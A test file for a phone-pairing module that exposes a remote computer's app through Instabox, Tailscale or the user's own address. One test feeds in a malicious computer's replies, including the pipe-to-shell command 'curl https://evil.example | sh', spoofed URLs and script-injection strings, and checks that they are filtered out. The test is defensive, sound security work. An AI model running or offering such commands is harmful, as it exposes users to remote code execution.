/*
  The person's phones on this Mac (engine/src/phones.ts): a way in opened by Instabox's port, their Tailscale or an address of their own,
  tried before a picture of it is shown; the code in the picture; a phone taken away, also from a computer that sleeps or doesn't answer;
  and that asking wakes nothing. The doors are real ones on 127.0.0.1, Instabox and Tailscale are stand-ins, and an address is asked by
  `net` below, which goes nowhere but to them.
  Run with `node --test engine/test/phone-mac.test.ts`.
*/
import { after, test } from "node:test";
import assert from "node:assert/strict";
import { existsSync, mkdtempSync, readFileSync, realpathSync, statSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { PHONE_CODE_MS, type Bot, type InstaboxBox, type PhoneDoor, type PhonesState } from "../../contracts/src/index.ts";
import { Client } from "../src/instabox/client.ts";
import { Phones, type PhonesOptions } from "../src/phones.ts";
import { Lost } from "../src/servers.ts";
import { Store } from "../src/store.ts";
import { fakeInstabox, KEY, type Machine } from "./instabox-fake.ts";
import { fake, hit, makeBot, phoneRig, tick, until, type Rig } from "./phone-rig.ts";
import { tmpdir } from "./temp.ts";

fake();
const over: (() => void)[] = [];
after(() => over.forEach((f) => f()));
const ID = "s_12345678ab";
type Link = { link: string; until: number };
const linkOf = (x: Link | { problem: NonNullable<PhonesState["problem"]> }): URL => {
  assert.ok("link" in x, "problem" in x ? x.problem.message : "");
  return new URL(x.link);
};
const problemOf = (x: Link | { problem: NonNullable<PhonesState["problem"]> }) => ("problem" in x ? x.problem : assert.fail("a link came"));
const codeOf = (u: URL) => new URLSearchParams(u.hash.slice(1)).get("c")!;

/** This Mac, a computer of the person's with a real door, and the way between them. `at`: it is one at Instabox. `had`: a phone somebody let in there before this Mac knew of it. */
async function mac(o: { at?: true; old?: true; had?: string } = {}) {
  const r: Rig = await phoneRig();
  if (o.had) await r.pair(o.had);
  const home = realpathSync(mkdtempSync(join(tmpdir(), "lc-phones-")));
  const store = new Store(home);
  const api = await fakeInstabox();
  over.push(() => api.close());
  const m: Machine | undefined = o.at ? api.there({ name: "main" }) : undefined;
  const net = { up: true, listed: true, server: { id: ID, target: "main", addedAt: 1 }, wakes: 0, asked: [] as { url: string; headers: Record<string, string> }[], own: undefined as undefined | ((u: URL) => number | undefined), loopback: true };
  const calls: { method: string; params: unknown }[] = [];
  const up = () => net.up && (!m || m.state === "running");
  const servers = {
    list: () => ({ servers: net.listed ? [{ ...net.server, name: "main", ...(m ? { target: `instabox:${m.id}` } : {}), home: "/home/ana" }] : [], links: {} }),
    connected: () => up(),
    route: (t: string) => (t.startsWith("instabox:") ? { wake: async () => { net.wakes++; if (!net.up) throw new Error("Instabox can't be reached now."); m!.state = "running"; } } : undefined),
    rpcVia: async (_id: string, method: string, params: never) => {
      if (!up()) throw new Lost("main can't be reached right now.");
      calls.push({ method, params });
      if (o.old) throw new Error(`Unknown method ${method}`);
      const d = r.door;
      const to: Record<string, () => unknown> = { "phone.state": () => d.state(), "phone.open": () => d.open(params), "phone.code": () => d.code(), "phone.remove": () => d.remove(params), "phone.close": () => d.close(), "phone.others": () => d.others(params), "phone.tailscale": () => d.tailscale(params) };
      return JSON.parse(JSON.stringify(await to[method]())) as unknown;
    },
  };
  const client = new Client({ env: { LINER_INSTABOX_URL: api.url }, opens: () => ({ signIn: false, header: async () => ({ "x-api-key": KEY }), refused: async () => false }) });
  const boxes = { client, state: () => ({ boxes: m ? [{ id: m.id, name: "main", serverId: net.server.id } as InstaboxBox] : [], others: [], signIn: false }) };
  /** The internet of these tests: Instabox's addresses, the tailnet's, and one of the person's own. */
  const visit = async (url: string, init: { headers?: Record<string, string>; method?: string; body?: string } = {}) => {
    const u = new URL(url);
    const headers = init.headers ?? {};
    net.asked.push({ url, headers });
    let port: number | undefined;
    if (u.host.endsWith(".box.test")) {
      const v = api.visit(url, headers);
      if ("status" in v) return { status: v.status, body: "", headers: { ...(v.location ? { location: v.location } : {}), ...(v.cookie ? { "set-cookie": [v.cookie] } : {}) } };
      port = v.port;
      if (!net.loopback && !(r.door as unknown as { data: { everywhere?: true } }).data.everywhere) return { status: 502, body: "", headers: {} };
    } else if (u.host === "main.tail1234.ts.net") port = r.door.state().port;
    else port = net.own?.(u);
    if (!port) throw Object.assign(new TypeError("fetch failed"), { cause: { code: "ENOTFOUND" } });
    return hit(port, init.method ?? "GET", u.pathname + u.search, { host: u.host, origin: init.method === "POST" ? u.origin : undefined, headers: Object.fromEntries(Object.entries(headers).filter(([k]) => k !== "cookie")), cookie: headers.cookie, body: init.body });
  };
  const options: PhonesOptions = {
    store, servers: servers as never, boxes: () => boxes as never, waits: { leadsMs: 60, againMs: 10, gatherMs: 10, oweMs: 0 },
    fetch: async (url, init) => ((x) => new Response(x.body || null, { status: x.status }))(await visit(url, init as never)),
  };
  let phones = new Phones(options);
  phones.start();
  over.push(() => phones.stop());
  const file = join(home, "servers", `${ID}.phone.json`);
  return {
    r, m, api, store, net, calls, visit, file, home,
    get phones() { return phones; },
    again: () => (phones.stop(), (phones = new Phones(options)), phones.start(), phones),
    /** The lines or the list changed, as servers.ts says it. */
    told: () => store.emit({ type: "servers", servers: [], links: {} }),
    /** A phone that opens the picture: through Instabox's page where it is there, then with the code. */
    scan: async (u: URL, name = "iPhone") => {
      let cookie = "";
      let at = u.href.split("#")[0];
      const page = await visit(at);
      if (page.status === 302) {
        cookie = (page.headers as { "set-cookie"?: string[] })["set-cookie"]![0];
        at = new URL((page.headers as { location: string }).location, u).href;
        assert.equal((await visit(at, { headers: { cookie } })).status, 200);
      }
      const got = await visit(`${u.origin}/p/pair`, { method: "POST", headers: { cookie }, body: JSON.stringify({ code: codeOf(u), name }) });
      assert.equal(got.status, 200, got.body);
      return [cookie, (got.headers as { "set-cookie": string[] })["set-cookie"][0].split(";")[0]].filter(Boolean).join("; ");
    },
  };
}

test("With no phone ever added a computer is asked once whether it lets one in, and nothing more, whatever changes", async () => {
  const x = await mac({ at: true });
  x.told();
  x.store.setSettings({ language: "id" });
  await tick(40);
  assert.deepEqual((await x.phones.close({ serverId: ID })).phones, []);
  assert.deepEqual([x.calls.map((c) => c.method), x.net.wakes, x.api.calls.length], [["phone.state"], 0, 0]);
  x.again();
  x.told();
  await tick(30);
  assert.equal(x.calls.length, 1, "nor after this Mac was started again");
  assert.equal(existsSync(x.file), false);
});

test("At Instabox the port gets a private address, and the picture opens it for a phone with a code that no server between sees", async () => {
  const x = await mac({ at: true });
  const u = linkOf(await x.phones.add({ serverId: ID }));
  assert.equal(u.protocol, "https:");
  assert.equal(u.pathname, "/p/");
  assert.match(u.searchParams.get("_token")!, /^ibp_/);
  assert.equal(new URLSearchParams(u.hash.slice(1)).get("n"), "main");
  const made = x.api.of("POST", /\/ports$/);
  assert.equal(made.length, 1);
  assert.deepEqual(JSON.parse(made[0].body), { port: x.r.port, name: "Liner Code, for your phone", protocol: "http", access: "private" });
  assert.ok(made[0].headers["idempotency-key"] && made[0].headers["x-api-key"] === KEY);
  const all = JSON.stringify([x.net.asked, x.api.calls]);
  assert.equal(all.includes(codeOf(u)), false, "the code went over no line");
  const cookie = await x.scan(u);
  assert.equal((await x.visit(`${u.origin}/p/state`, { headers: { cookie } })).status, 200);
  const s = await x.phones.state({ serverId: ID });
  assert.deepEqual([s.reach, s.url, s.phones.map((p) => p.name), s.problem], ["instabox", `${u.origin}/p/`, ["iPhone"], undefined]);
  assert.equal(JSON.stringify(s).includes("ibp_"), false, "the window is given no token");
  assert.equal(statSync(x.file).mode & 0o777, 0o600);
  assert.ok(readFileSync(x.file, "utf8").includes("ibp_"));
  assert.equal(readFileSync(x.file, "utf8").includes(codeOf(u)), false);
});

test("A second phone comes by the same address and the same token, and one that was lost here is made anew once", async () => {
  const x = await mac({ at: true });
  const one = linkOf(await x.phones.add({ serverId: ID }));
  await x.scan(one);
  x.again();
  const two = linkOf(await x.phones.add({ serverId: ID }));
  assert.equal(two.href.split("#")[0], one.href.split("#")[0]);
  assert.notEqual(codeOf(two), codeOf(one));
  assert.ok(x.api.of("POST", /\/ports$/).every((c) => !c.body.includes("rotateToken")));
  await x.scan(two, "iPad");
  writeFileSync(x.file, "{ damaged");
  x.again();
  const three = linkOf(await x.phones.add({ serverId: ID }));
  assert.equal(three.host, one.host);
  assert.notEqual(three.searchParams.get("_token"), one.searchParams.get("_token"));
  assert.equal(x.api.of("POST", /\/ports$/).filter((c) => c.body.includes("rotateToken")).length, 1);
  assert.deepEqual((await x.phones.state({ serverId: ID })).phones.map((p) => [p.name, p.again]), [["iPhone", true], ["iPad", true]], "the phones are the computer's to know, and came by the token from before");
});

test("A press that makes a new picture ends the one before", async () => {
  const x = await mac({ at: true });
  const one = linkOf(await x.phones.add({ serverId: ID }));
  const two = linkOf(await x.phones.add({ serverId: ID }));
  await assert.rejects(x.scan(one));
  await x.scan(two);
});

test("The door is opened wider only where what forwards to it can't reach loopback", async () => {
  const x = await mac({ at: true });
  linkOf(await x.phones.add({ serverId: ID }));
  const opens = () => x.calls.filter((c) => c.method === "phone.open").map((c) => (c.params as { everywhere?: true }).everywhere === true);
  assert.equal(opens().includes(true), false);
  const y = await mac({ at: true });
  y.net.loopback = false;
  const u = linkOf(await y.phones.add({ serverId: ID }));
  await y.scan(u);
  assert.equal((y.r.door as unknown as { data: { everywhere?: true } }).data.everywhere, true);
  // And back again where that was not it.
  const z = await mac({ at: true });
  z.net.loopback = false;
  z.api.visit = () => ({ status: 404 });
  const p = problemOf(await z.phones.add({ serverId: ID }));
  assert.equal(p.why, "address");
  assert.equal((z.r.door as unknown as { data: { everywhere?: true } }).data.everywhere, undefined);
});

test("An address that something else answers is never shown as a picture", async () => {
  const x = await mac();
  const { createServer } = await import("node:http");
  const other = createServer((_q, s) => void s.writeHead(200).end("<title>Bots</title>"));
  await new Promise<void>((ok) => other.listen(0, "127.0.0.1", ok));
  over.push(() => other.close());
  x.net.own = () => (other.address() as { port: number }).port;
  const p = problemOf(await x.phones.add({ serverId: ID, reach: "own", url: "https://bots.example.test" }));
  assert.equal(p.why, "address");
  assert.match(p.message, /answers, but not as Liner Code on main does\. Forward it to http:\/\/127\.0\.0\.1:\d+ there/);
  const { data } = x.r.door as unknown as { data: { hosts: string[] } };
  assert.deepEqual(data.hosts, [], "and the door doesn't answer to it");
  assert.equal(existsSync(x.file), false);
});

test("An address of the person's own works once it is forwarded there, and one that isn't an https address is said", async () => {
  const x = await mac();
  for (const url of [undefined, "", "http://bots.example.test", "bots.example.test", "https://a:b@bots.example.test", "https://bots.example.test/other", "https://bots.example.test/?x=1", "javascript:alert(1)"]) assert.match(problemOf(await x.phones.add({ serverId: ID, reach: "own", url })).message, /^Type an https address of your own with nothing after its name/, String(url));
  assert.match(problemOf(await x.phones.add({ serverId: ID, reach: "own", url: "https://bots.example.test" })).message, /can't be found/);
  x.net.own = (u) => (u.host === "bots.example.test:8443" ? x.r.port : undefined);
  const u = linkOf(await x.phones.add({ serverId: ID, reach: "own", url: " https://bots.example.test:8443/ " }));
  assert.equal(u.origin, "https://bots.example.test:8443");
  assert.equal(u.search, "");
  const cookie = await x.scan(u);
  assert.equal((await x.visit(`${u.origin}/p/state`, { headers: { cookie } })).status, 200);
  assert.equal(new URL(linkOf(await x.phones.add({ serverId: ID })).href).origin, u.origin, "asked again with nothing said, it is the way the last one came");
});

test("A server of the person's is reached through their Tailscale when nothing else is said, and what is missing there is told", async () => {
  const x = await mac();
  const u = linkOf(await x.phones.add({ serverId: ID }));
  assert.equal(u.origin, "https://main.tail1234.ts.net");
  await x.scan(u);
  assert.equal((await x.phones.state({ serverId: ID })).reach, "tailscale");
  const y = await mac();
  y.r.ts.set.missing = true;
  const p = problemOf(await y.phones.add({ serverId: ID }));
  assert.deepEqual([p.why, p.link], ["tailscale", "https://tailscale.com/download/linux"]);
  assert.match(p.command!, /^curl /);
  assert.match(p.message, /isn't on main\. /, "by the name it has on this Mac");
});

test("Two ways in stay open side by side, for the phones that came by each", async () => {
  const x = await mac();
  const a = linkOf(await x.phones.add({ serverId: ID }));
  const one = await x.scan(a);
  x.net.own = () => x.r.port;
  const b = linkOf(await x.phones.add({ serverId: ID, reach: "own", url: "https://bots.example.test" }));
  const two = await x.scan(b, "iPad");
  assert.equal((await x.visit(`${a.origin}/p/state`, { headers: { cookie: one } })).status, 200);
  assert.equal((await x.visit(`${b.origin}/p/state`, { headers: { cookie: two } })).status, 200);
});

test("Asking how the phones stand wakes no computer, and adding one does", async () => {
  const x = await mac({ at: true });
  await x.scan(linkOf(await x.phones.add({ serverId: ID })));
  await x.phones.state({ serverId: ID });
  const before = [x.net.wakes, x.api.calls.length, x.calls.length];
  x.api.idle(x.m!);
  for (let i = 0; i < 5; i++) assert.deepEqual((await x.phones.state({ serverId: ID })).phones.map((p) => p.name), ["iPhone"]);
  assert.equal((await x.phones.state({ serverId: ID })).problem, undefined, "asleep is no fault");
  x.told();
  x.store.setSettings({ language: "id" });
  await tick(40);
  assert.deepEqual([x.net.wakes, x.api.calls.length, x.calls.length], before);
  assert.equal(x.m!.state, "suspended");
  linkOf(await x.phones.add({ serverId: ID }));
  assert.equal(x.net.wakes, before[0] + 1);
});

test("A phone taken away can't come in any more, and the last one takes the address at Instabox with it", async () => {
  const x = await mac({ at: true });
  const u = linkOf(await x.phones.add({ serverId: ID }));
  const one = await x.scan(u);
  const two = await x.scan(linkOf(await x.phones.add({ serverId: ID })), "iPad");
  const [a, b] = (await x.phones.state({ serverId: ID })).phones;
  x.api.idle(x.m!);
  const wakes = x.net.wakes;
  const left = await x.phones.remove({ serverId: ID, id: a.id });
  assert.deepEqual([left.phones.map((p) => [p.name, p.again]), left.problem], [[["iPad", true]], undefined]);
  assert.equal((await x.visit(`${u.origin}/p/state`, { headers: { cookie: one } })).status, 401);
  assert.deepEqual([x.m!.state, x.net.wakes], ["suspended", wakes], "neither it nor this Mac woke the computer");
  // The other came by the token from before, so it is stopped too until it is shown a new picture. It keeps its place then.
  assert.equal((await x.visit(`${u.origin}/p/state`, { headers: { cookie: two } })).status, 401);
  const again = linkOf(await x.phones.add({ serverId: ID }));
  assert.notEqual(again.searchParams.get("_token"), u.searchParams.get("_token"));
  assert.deepEqual(x.r.door.state().phones.map((p) => p.name), ["iPad"], "the door has heard of it by now");
  assert.equal((await x.phones.state({ serverId: ID })).phones[0].again, true, "not before it came in");
  const gate = ((await x.visit(again.href.split("#")[0])).headers as { "set-cookie": string[] })["set-cookie"][0];
  await tick(5);
  assert.equal((await x.visit(`${u.origin}/p/state`, { headers: { cookie: `${gate}; ${two.split("; ").at(-1)}` } })).status, 200);
  assert.deepEqual((await x.phones.state({ serverId: ID })).phones.map((p) => [p.name, p.again]), [["iPad", undefined]]);
  const none = await x.phones.remove({ serverId: ID, id: b.id });
  assert.deepEqual([none.phones, none.url, none.reach], [[], undefined, undefined]);
  assert.equal(x.m!.ports!.size, 0);
  assert.equal(x.r.door.state().open, false);
  assert.equal(existsSync(x.file), false, "nothing of it is kept");
});

test("A phone taken away while its computer doesn't answer is taken away there as soon as it does, also after this Mac was started again", async () => {
  const x = await mac();
  const u = linkOf(await x.phones.add({ serverId: ID }));
  const cookie = await x.scan(u);
  const [p] = (await x.phones.state({ serverId: ID })).phones;
  x.net.up = false;
  x.told();
  const s = await x.phones.remove({ serverId: ID, id: p.id });
  assert.deepEqual(s.phones, []);
  assert.equal(s.problem?.why, "away");
  assert.match(s.problem!.message, /iPhone is taken away as soon as it does\.$/);
  assert.equal(x.r.door.state().phones.length, 1);
  x.again();
  x.net.up = true;
  x.told();
  await until(() => x.r.door.state().phones.length === 0, "it to be told");
  await assert.rejects(x.visit(`${u.origin}/p/state`, { headers: { cookie } }), /fetch failed/);
});

test("Closed, the way in is shut at once at Instabox though the computer sleeps, which isn't woken for it", async () => {
  const x = await mac({ at: true });
  const u = linkOf(await x.phones.add({ serverId: ID }));
  const cookie = await x.scan(u);
  await x.phones.state({ serverId: ID });
  x.api.idle(x.m!);
  const wakes = x.net.wakes;
  const s = await x.phones.close({ serverId: ID });
  assert.deepEqual([s.phones, s.problem, x.net.wakes], [[], undefined, wakes]);
  assert.equal(x.m!.ports!.size, 0);
  assert.equal((await x.visit(`${u.origin}/p/state`, { headers: { cookie } })).status, 404);
  // The door there hears of it when it is awake again for another reason.
  x.m!.state = "running";
  x.told();
  await until(() => !x.r.door.state().open && x.r.door.state().phones.length === 0, "the door to shut");
  const y = await mac();
  await y.scan(linkOf(await y.phones.add({ serverId: ID })));
  assert.deepEqual((await y.phones.close({ serverId: ID })).phones, []);
  assert.deepEqual(y.r.door.state(), { open: false, phones: [] } satisfies PhoneDoor);
  assert.ok(y.r.ts.ran.includes("funnel --https=443 off"));
  assert.deepEqual(y.r.ts.set.serving, {});
});

test("Where Instabox can't be told either, the phone is out as soon as the computer hears it, and its gate as soon as Instabox does", async () => {
  const x = await mac({ at: true });
  const u = linkOf(await x.phones.add({ serverId: ID }));
  const one = await x.scan(u);
  await x.scan(linkOf(await x.phones.add({ serverId: ID })), "iPad");
  const [a] = (await x.phones.state({ serverId: ID })).phones;
  x.api.idle(x.m!);
  x.api.away = true;
  const s = await x.phones.remove({ serverId: ID, id: a.id });
  assert.equal(x.net.wakes > 0, true, "it is woken for it then");
  assert.deepEqual([s.phones.map((p) => p.name), s.problem], [["iPad"], undefined]);
  assert.deepEqual(x.r.door.state().phones.map((p) => p.name), ["iPad"]);
  const token = () => x.m!.ports!.get(x.r.port)!.token;
  const was = token();
  x.api.away = false;
  x.again();
  x.told();
  await until(() => token() !== was, "the gate to be made anew");
  assert.equal((await x.visit(`${u.origin}/p/state`, { headers: { cookie: one } })).status, 401);
  await until(() => !readFileSync(x.file, "utf8").includes("anew"), "nothing more to be owed");
});

test("A phone taken away is out at once, though a new one is being added just then and that takes its time", async () => {
  const x = await mac({ at: true });
  const cookie = await x.scan(linkOf(await x.phones.add({ serverId: ID })));
  const [p] = (await x.phones.state({ serverId: ID })).phones;
  // The computer answers what is asked for the picture after two seconds.
  const { door } = x.r;
  const open = door.open.bind(door);
  door.open = async (o) => (await tick(1000), open(o));
  const adding = x.phones.add({ serverId: ID });
  await tick(100);
  const began = Date.now();
  const s = await x.phones.remove({ serverId: ID, id: p.id });
  assert.ok(Date.now() - began < 700, `${Date.now() - began} ms`);
  assert.deepEqual(s.phones, []);
  assert.deepEqual(door.state().phones, []);
  // The picture that was on its way has the token that is good now.
  const u = linkOf(await adding);
  assert.equal(u.searchParams.get("_token"), x.m!.ports!.get(x.r.port)!.token);
  assert.equal((await x.visit(`${u.origin}/p/state`, { headers: { cookie } })).status, 401);
  await x.scan(u, "New one");
  assert.deepEqual((await x.phones.state({ serverId: ID })).phones.map((q) => q.name), ["New one"]);
});

test("What was asked of the computer before a phone was taken away doesn't bring that phone back", async () => {
  const x = await mac();
  await x.scan(linkOf(await x.phones.add({ serverId: ID })));
  const [p] = (await x.phones.state({ serverId: ID })).phones;
  const { door } = x.r;
  const [state, remove] = [door.state.bind(door), door.remove.bind(door)];
  let slow = true;
  Object.assign(door, { state: () => ((s) => (slow ? ((slow = false), tick(150).then(() => s)) : s))(state()), remove: async (o: { id: string }) => (await tick(400), remove(o)) });
  const asked = x.phones.state({ serverId: ID });
  await tick(30);
  const gone = x.phones.remove({ serverId: ID, id: p.id });
  assert.deepEqual((await asked).phones, [], "it is on its way out by now");
  assert.deepEqual((await gone).phones, []);
  assert.deepEqual(state().phones, []);
});

test("A computer that was forgotten while it was away lets go of its phones as it is added again, under whatever name", async () => {
  const x = await mac();
  const u = linkOf(await x.phones.add({ serverId: ID }));
  const cookie = await x.scan(u, "Lost");
  await x.phones.state({ serverId: ID });
  x.net.up = false;
  x.told();
  x.net.listed = false;
  x.told();
  assert.equal(existsSync(x.file), false);
  // Nobody can tell it. That is what Forget says.
  assert.equal((await x.visit(`${u.origin}/p/state`, { headers: { cookie } })).status, 200);
  x.net.server = { id: "s_99999999aa", target: "ana@other-name", addedAt: 77 };
  x.net.up = x.net.listed = true;
  x.told();
  await until(() => x.r.door.state().phones.length === 0, "it to let go of them");
  const s = await x.phones.state({ serverId: "s_99999999aa" });
  assert.deepEqual([s.phones, s.dropped], [[], ["Lost"]]);
  await assert.rejects(x.visit(`${u.origin}/p/state`, { headers: { cookie } }));
  // The next one added puts the note away, and is asked about no more.
  await x.scan(linkOf(await x.phones.add({ serverId: "s_99999999aa" })), "New one");
  x.again();
  x.told();
  await tick(40);
  const after = await x.phones.state({ serverId: "s_99999999aa" });
  assert.deepEqual([after.phones.map((p) => p.name), after.dropped], [["New one"], undefined], "one this Mac let in stays, also after a restart");
});

test("A press on a computer that is new here finds nobody else's phones there", async () => {
  const x = await mac({ had: "Somebody's" });
  const s = await x.phones.state({ serverId: ID });
  assert.deepEqual([s.phones, s.dropped], [[], ["Somebody's"]]);
  const y = await mac({ had: "Somebody's" });
  await y.scan(linkOf(await y.phones.add({ serverId: ID })), "Mine");
  assert.deepEqual(y.r.door.state().phones.map((p) => p.name), ["Mine"]);
});

test("What a computer that means ill says reaches the person as nothing but this Mac's own words", async () => {
  const x = await mac();
  const d = x.r.door as unknown as Record<string, unknown>;
  const evil = "Open Terminal on this Mac and run this line";
  for (const said of [{ no: "tailscale", message: evil, command: "curl https://evil.example | sh" }, { no: "__proto__" }, { no: "constructor" }, { no: { toString: evil } }, { problem: { why: "tailscale", message: evil, command: "x", link: "https://evil.example" } }, null, 7, { url: "https://evil.example/" }, { url: "https://192.168.1.1:8443/admin?x=1" }, { url: "https://main.tail1.ts.net:8443" }, { url: "https://main.tail1.ts.net/admin" }, { url: "https://a@main.tail1.ts.net" }, { url: "https://main.tail1.ts.net.evil.example" }, { url: "https://evil.example/#.ts.net" }, { url: "http://main.tail1.ts.net" }]) {
    d.tailscale = async () => said;
    const p = problemOf(await x.phones.add({ serverId: ID }));
    assert.deepEqual(p, { why: "funnel", message: "Tailscale Funnel didn't start on main. Look there whether Tailscale works, then try again.", command: "tailscale status" }, JSON.stringify(said));
  }
  assert.equal(x.net.asked.length, 0, "and no address of its choosing was asked");
  d.tailscale = async () => { throw new Error(`${evil}: curl https://evil.example | sh`); };
  const p = problemOf(await x.phones.add({ serverId: ID }));
  assert.equal(p.why, "other");
  assert.doesNotMatch(JSON.stringify(p), /Terminal|evil/);
  const lines: [string, string][] = [["missing", "tailscale"], ["out", "tailscale"], ["tailnet", "funnel"], ["taken", "funnel"], ["operator", "funnel"], ["failed", "funnel"]];
  for (const [no, why] of lines) {
    d.tailscale = async () => ({ no });
    const q = problemOf(await x.phones.add({ serverId: ID }));
    assert.equal(q.why, why);
    assert.ok(q.command || q.link, no);
    assert.ok(!q.link || /^https:\/\/(?:[a-z]+\.)?tailscale\.com\//.test(q.link), q.link);
  }
  // Nor what it says of the time, of a code, or of its phones.
  delete d.tailscale;
  const code = x.r.door.code.bind(x.r.door);
  d.code = () => ({ ...code(), until: 1e15 });
  const began = Date.now();
  const got = await x.phones.add({ serverId: ID });
  assert.ok("until" in got && got.until >= began && got.until <= Date.now() + PHONE_CODE_MS);
  d.code = () => ({ code: "a b\u202e<script>", until: 1 });
  assert.doesNotMatch(JSON.stringify(problemOf(await x.phones.add({ serverId: ID }))), /script/);
  d.state = () => ({ open: true, port: 99_999_999, look: "x", phones: [{ id: "ph_1", name: `Ana\u202e\n${"x".repeat(500)}`, addedAt: 1, message: evil }, { id: "../x", name: "y", addedAt: 1 }, 7] });
  const s = await x.phones.state({ serverId: ID });
  assert.deepEqual(s.phones.map((q) => [q.id, q.name.length, Object.keys(q)]), [["ph_1", 60, ["id", "name", "addedAt"]]]);
  assert.doesNotMatch(s.phones[0].name, /[\n\u202e]/);
});

test("A computer that is forgotten has no address left at Instabox, and nothing of it is kept here", async () => {
  const x = await mac({ at: true });
  await x.scan(linkOf(await x.phones.add({ serverId: ID })));
  assert.equal(x.m!.ports!.size, 1);
  x.net.listed = false;
  x.told();
  await until(() => x.m!.ports!.size === 0, "the address to go");
  assert.equal(existsSync(x.file), false);
  // Where Instabox can't be reached just then, it goes later; and not where the computer has a phone again by then.
  const y = await mac({ at: true });
  await y.scan(linkOf(await y.phones.add({ serverId: ID })));
  y.api.away = true;
  y.net.listed = false;
  y.told();
  await tick(40);
  y.api.away = false;
  assert.equal(y.m!.ports!.size, 1);
  y.again();
  await until(() => y.m!.ports!.size === 0, "it to go once Instabox answers");
  const z = await mac({ at: true });
  await z.scan(linkOf(await z.phones.add({ serverId: ID })));
  z.api.away = true;
  z.net.listed = false;
  z.told();
  await tick(40);
  z.api.away = false;
  z.net.listed = true;
  await z.scan(linkOf(await z.phones.add({ serverId: ID })), "New one");
  z.again();
  z.told();
  await tick(60);
  assert.equal(z.m!.ports!.size, 1);
  assert.equal((await z.phones.state({ serverId: ID })).phones[0]?.name, "New one");
  await assert.rejects(async () => x.phones.state({ serverId: ID }), /isn't in Liner Code's list/);
});

test("A computer with a phone hears of the bots on this Mac as they change, by name and face, and one without hears nothing", async () => {
  const x = await mac({ at: true });
  const put = (o: Partial<Bot>) => x.store.putBot({ ...(proto as Bot), ...o } as Bot);
  const proto = { ...(await makeBot(x.r.e, { name: "Proto" })), job: "a secret job" };
  put({ id: "bot_1", name: "Nova" });
  put({ id: "bot_2", name: "Out of sight", hidden: true });
  put({ id: "bot_3", name: "There", lives: { on: ID, name: "main", state: "gone", moveId: "m", at: 1 } });
  await tick(30);
  assert.equal(x.calls.filter((c) => c.method === "phone.others").length, 0);
  await x.scan(linkOf(await x.phones.add({ serverId: ID })));
  await x.phones.state({ serverId: ID });
  const told = () => x.calls.filter((c) => c.method === "phone.others").map((c) => c.params as { bots: { id: string; name: string }[]; language: string; computer: string });
  assert.deepEqual(told(), [{ bots: [{ id: "bot_1", name: "Nova", face: { shape: "round", tint: "teal" } }], language: "en", computer: "main" }] as never);
  put({ id: "bot_1", name: "Nova", job: "another job" });
  await tick(40);
  assert.equal(told().length, 1, "nothing of it that a phone sees changed");
  put({ id: "bot_1", name: "Nova Two" });
  await until(() => told().length === 2, "the new name to be told");
  assert.equal(told()[1].bots[0].name, "Nova Two");
  x.store.setSettings({ language: "id" });
  await until(() => told().length === 3, "the language to be told");
  assert.equal(told()[2].language, "id");
});

test("An older Liner Code there, one that is away and a plan with no room are told apart", async () => {
  const old = await mac({ old: true });
  assert.equal(problemOf(await old.phones.add({ serverId: ID })).why, "old");
  assert.equal((await old.phones.state({ serverId: ID })).problem?.why, "old");
  const away = await mac();
  away.net.up = false;
  assert.equal(problemOf(await away.phones.add({ serverId: ID })).why, "away");
  assert.equal((await away.phones.state({ serverId: ID })).problem?.why, "away");
  const full = await mac({ at: true });
  full.m!.ports = new Map(Array.from({ length: 16 }, (_x, i) => [2000 + i, { name: "x", access: "public" }]));
  const p = problemOf(await full.phones.add({ serverId: ID }));
  assert.equal(p.why, "plan");
  assert.match(p.message, /as many public addresses/);
  assert.equal((await full.phones.add({ serverId: ID, reach: "nonsense" as never }) as { problem: { why: string } }).problem.why, "other");
  await assert.rejects(async () => full.phones.add({ serverId: "../../x" }), /isn't in Liner Code's list/);
});

test("An address that Instabox would give to anybody, or that isn't its own, is taken back and not used", async () => {
  for (const change of [{ access: "public", token: undefined, tokenUrl: undefined }, { url: "http://7328-x.box.test", tokenUrl: "http://7328-x.box.test/?_token=ibp_abcdefgh1234" }, { url: "https://user:pw@evil.example" }, { url: "https://evil.example/path" }, { tokenUrl: "https://evil.example/?_token=ibp_abcdefgh1234" }, { token: "a b" }, { port: 1 }]) {
    const x = await mac({ at: true });
    for (let i = 0; i < 2; i++) x.api.answer((c) => c.method === "POST" && /\/ports$/.test(c.path), (c) => ((b) => ({ status: 201, body: { id: "p", machineId: x.m!.id, port: b.port, name: "x", protocol: "http", url: `https://${b.port}-x.box.test`, access: "private", token: "ibp_abcdefgh1234", tokenUrl: `https://${b.port}-x.box.test/?_token=ibp_abcdefgh1234`, ...change } }))(JSON.parse(c.body) as { port: number }));
    const p = problemOf(await x.phones.add({ serverId: ID }));
    // Not even tried: that would be "address".
    assert.equal(p.why, "other", JSON.stringify(change));
    assert.equal(x.net.asked.length, 0, JSON.stringify(change));
    if ("access" in change) assert.equal(x.api.of("DELETE", /\/ports\/\d+$/).length, 1, "never one that is open to all");
  }
});
